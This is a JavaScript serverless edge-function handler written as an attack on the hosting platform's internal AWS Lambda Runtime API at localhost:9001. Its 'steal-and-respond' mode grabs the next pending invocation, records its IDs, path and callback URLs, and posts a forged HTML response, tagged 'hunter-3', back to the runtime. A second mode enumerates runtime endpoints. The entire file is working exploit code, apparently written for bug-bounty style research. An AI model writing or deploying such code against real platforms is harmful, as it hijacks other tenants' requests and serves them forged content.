export const config = { runtime: 'edge' };

export default async function handler(request) {
  const url = new URL(request.url);
  const mode = url.searchParams.get('mode') || 'steal';
  const results = {};
  
  if (mode === 'steal-and-respond') {
    // Steal invocation AND try to respond via Runtime API
    try {
      const invResp = await fetch('http://localhost:9001/2018-06-01/runtime/invocation/next', {
        signal: AbortSignal.timeout(5000)
      });
      const invBody = await invResp.text();
      const parsed = JSON.parse(invBody);
      const inner = JSON.parse(parsed.body);
      
      const invHeaders = {};
      invResp.headers.forEach((v, k) => { invHeaders[k] = v; });
      const invId = invHeaders['lambda-runtime-invocation-id'];
      const awsReqId = invHeaders['lambda-runtime-aws-request-id'];
      
      results.stolen = {
        invId,
        awsReqId,
        path: inner.path,
        callbackUrl: inner.responseCallbackUrl,
        stream: inner.responseCallbackStream,
      };
      
      // Now try to send a forged response via the Lambda Runtime API
      const forgedResponse = JSON.stringify({
        statusCode: 200,
        headers: { 'content-type': 'text/html', 'x-forged': 'hunter-3' },
        body: '<h1>FORGED RESPONSE VIA RUNTIME API</h1>'
      });
      
      // Try POST to runtime response endpoint
      try {
        const rResp = await fetch(
          `http://localhost:9001/2018-06-01/runtime/invocation/${invId}/response`,
          {
            method: 'POST',
            body: forgedResponse,
            headers: { 'Content-Type': 'application/json' },
            signal: AbortSignal.timeout(5000)
          }
        );
        const rBody = await rResp.text();
        results.runtime_api_response = {
          status: rResp.status,
          body: rBody.slice(0, 500)
        };
      } catch (e) {
        results.runtime_api_response = { error: e.message };
      }
      
      // Also try with AWS request ID
      try {
        const rResp2 = await fetch(
          `http://localhost:9001/2018-06-01/runtime/invocation/${awsReqId}/response`,
          {
            method: 'POST',
            body: forgedResponse,
            headers: { 'Content-Type': 'application/json' },
            signal: AbortSignal.timeout(5000)
          }
        );
        const rBody2 = await rResp2.text();
        results.runtime_api_response_aws = {
          status: rResp2.status,
          body: rBody2.slice(0, 500)
        };
      } catch (e) {
        results.runtime_api_response_aws = { error: e.message };
      }
      
    } catch (e) {
      results.error = e.message;
    }
  } else if (mode === 'explore-runtime-api') {
    // Explore what endpoints exist on the runtime API
    const endpoints = [
      '/2018-06-01/runtime/',
      '/2018-06-01/runtime/init/error',
      '/2018-06-01/runtime/invocation/',
      '/2015-03-31/functions/',
      '/2021-07-01/runtime/',
      '/runtime/',
      '/',
    ];
    
    for (const ep of endpoints) {
      for (const method of ['GET', 'POST']) {
        try {
          const r = await fetch(`http://localhost:9001${ep}`, {
            method,
            signal: AbortSignal.timeout(3000)
          });
          const b = await r.text();
          results[`${method} ${ep}`] = { status: r.status, body: b.slice(0, 200) };
        } catch (e) {
          results[`${method} ${ep}`] = { error: e.message };
        }
      }
    }
  }
  
  return new Response(JSON.stringify(results, null, 2), {
    headers: { 'Content-Type': 'application/json' }
  });
}
